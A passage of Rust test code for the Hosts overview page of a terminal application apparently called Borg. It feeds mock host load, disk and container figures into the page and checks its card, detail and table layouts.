    let hosts = vec![
        paired("web-01", None),
        paired("db-01", None),
        paired("ci-runner", None),
        paired("mac-mini", None),
        paired("ubuntu-hel1", None),
        paired("test-trash", Some(now - Duration::from_secs(3 * 86_400))),
        paired("old-nas", None),
    ];
    let answered = stage.started;
    let later = stage.started + Duration::from_secs(40);
    borg_core::update(&mut stage.state, Msg::HostsListed(Ok(hosts)), answered);
    let mut send = |name: &str, heard: borg_core::HostHeard, at: Instant| {
        borg_core::update(&mut stage.state, Msg::HostAnswered { identity: format!("key-{name}"), answer: heard }, at);
    };
    let mut web = host_figures(HostLoad {
        cores: 8,
        cpu: 3_100,
        load: 80,
        used: 10 * GIB,
        total: 16 * GIB,
        disk: (50 * GIB, 4 * GIB),
    });
    web.watch = Some(borg_core::WatchFigures { on: true, unread_alerts: 1, ..Default::default() });
    web.containers = Some(borg_core::ContainerFigures { running: 7, total: 8, troubled: 0 });
    send("web-01", host_reply("web-01", CURRENT, 3, Some(web)), later);
    let mut db = host_figures(HostLoad {
        cores: 16,
        cpu: 8_800,
        load: 930,
        used: 23 * GIB,
        total: 32 * GIB,
        disk: (480 * GIB, 290 * GIB),
    });
    db.watch = Some(borg_core::WatchFigures {
        on: true,
        learning_until: Some(SystemTime::now() + Duration::from_secs(3 * 86_400 - 60)),
        ..Default::default()
    });
    send("db-01", host_reply("db-01", CURRENT, 1, Some(db)), later);
    let mut ci = host_figures(HostLoad {
        cores: 4,
        cpu: 10_000,
        load: 1_000,
        used: 31 * GIB,
        total: 32 * GIB,
        disk: (240 * GIB, 80 * GIB),
    });
    ci.containers = Some(borg_core::ContainerFigures { running: 12, total: 14, troubled: 1 });
    send("ci-runner", host_reply("ci-runner", "0.11.4", 1, Some(ci)), later);
    let mini = host_figures(HostLoad {
        cores: 8,
        cpu: 1_200,
        load: 180,
        used: 7 * GIB,
        total: 16 * GIB,
        disk: (460 * GIB, 210 * GIB),
    });
    send("mac-mini", host_reply("mac-mini", CURRENT, 2, Some(mini)), answered);
    send("mac-mini", borg_core::HostHeard::Silent, answered + Duration::from_secs(10));
    send("ubuntu-hel1", host_reply("ubuntu-hel1", "0.10.2", 1, None), later);
    send("test-trash", borg_core::HostHeard::Offline, later);
    send("old-nas", borg_core::HostHeard::Offline, later);
    Ok(())
}

/// The Hosts page from the Remote menu: a card for each paired host with its load, memory, fullest
/// disk, watcher and containers, offline hosts on one line, the selected host's facts beside the
/// cards once Alt-W gives them half the width, and a table when V asks for one.
#[test]
fn hosts_show_a_card_for_each_paired_host() -> Result<()> {
    let mut stage = stage(GridSize { cols: 120, rows: 32 }, Motion::STILL)?;
    stage.send(Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::HostsOverview)));
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "Reading the paired hosts")?;
    check("hosts_loading", &stage, buffer)?;

    send_hosts(&mut stage)?;
    let at = stage.started + Duration::from_secs(40);
    let buffer = stage.render(at)?;
    ensure_text(&buffer, "Offline: old-nas · test-trash, seen")?;
    ensure_text(&buffer, "Not answering for 30 seconds")?;
    ensure_text(&buffer, "40 seconds old")?;
    check("hosts_cards", &stage, buffer)?;

    stage.send(Msg::Resize { cols: 80, rows: 24 });
    let buffer = stage.render(at)?;
    anyhow::ensure!(stage.state.hosts.columns() == Some(2), "80 cells fit two cards");
    check("hosts_cards_80", &stage, buffer)?;

    stage.send(Msg::Resize { cols: 120, rows: 32 });
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(at)?;
    anyhow::ensure!(!stage.state.hosts.expanded, "Alt-W shows the facts beside the cards");
    ensure_text(&buffer, "older than this Borg")?;
    ensure_text(&buffer, "Pre-quantum (X25519)")?;
    check("hosts_details", &stage, buffer)?;

    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT))).send(key(KeyCode::Char('v')));
    let buffer = stage.render(at)?;
    anyhow::ensure!(stage.state.hosts.columns().is_none(), "V shows the hosts as rows");
    ensure_text(&buffer, "old-nas")?;
    check("hosts_rows", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    anyhow::ensure!(!stage.state.hosts.is_open(), "Esc closes the page");
    Ok(())
}
